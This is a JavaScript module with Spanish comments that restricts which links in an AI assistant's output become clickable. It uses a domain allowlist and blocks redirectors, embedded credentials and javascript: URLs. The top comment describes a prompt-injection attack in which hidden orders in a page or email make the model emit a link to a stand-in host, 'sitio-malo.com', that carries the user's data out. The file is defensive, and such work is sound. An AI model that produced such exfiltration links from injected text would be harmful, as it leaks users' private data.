// Links en lo que escribe el modelo: solo se vuelven tocables los de sitios conocidos (lista blanca). Un texto con
// órdenes escondidas (una página, un correo) podía hacer que Ónix escribiera https://sitio-malo.com/?d=<tus datos> y,
// con un toque, mandarlos. Los demás se ven como texto (se pueden copiar) y nunca se cargan imágenes de fuera.
// La misma lista está en ui/index.html (la isla) y en nucleo/enlaces_seguros.py (pruebas).
export const DOMINIOS = [
  "onixpin.com", "google.com", "google.com.mx", "youtube.com", "youtu.be", "spotify.com", "wa.me", "whatsapp.com",
  "claude.ai", "anthropic.com", "github.com", "apple.com", "wikipedia.org", "instructure.com", "tec.mx",
  "amazon.com.mx", "mercadolibre.com.mx", "liverpool.com.mx", "walmart.com.mx", "gob.mx", "microsoft.com", "office.com",
  "live.com", "notion.so", "canva.com", "zoom.us", "uber.com", "rappi.com.mx", "didiglobal.com",
];

export function linkSeguro(u) {
  let x;
  try { x = new URL(String(u || "")); } catch (e) { return false; }
  if (x.protocol !== "https:" || x.username || x.password || (x.port && x.port !== "443")) return false;
  // un redireccionador (google.com/url?q=https://otro…) es salir a cualquier lado: no
  if (/https?(:|%3A)/i.test(x.search + x.hash) || /%2F%2F/i.test(x.search)) return false;
  const h = x.hostname.toLowerCase();
  if (typeof location !== "undefined" && h === location.hostname) return true;
  return DOMINIOS.some((d) => h === d || h.endsWith("." + d));
}

// El link de un proyecto de archivos: solo vale si es de Google Drive o Docs. El resultado lo escribe un agente que
// trabajó con archivos de otros: sin esto podía pintar «Abrir en Drive» hacia cualquier página (o un javascript:).
export function linkDeDrive(u) {
  let x;
  try { x = new URL(String(u || "")); } catch (e) { return ""; }
  const bien = x.protocol === "https:" && !x.username && !x.password && (!x.port || x.port === "443")
    && (x.hostname === "drive.google.com" || x.hostname === "docs.google.com");
  return bien ? x.href : "";
}
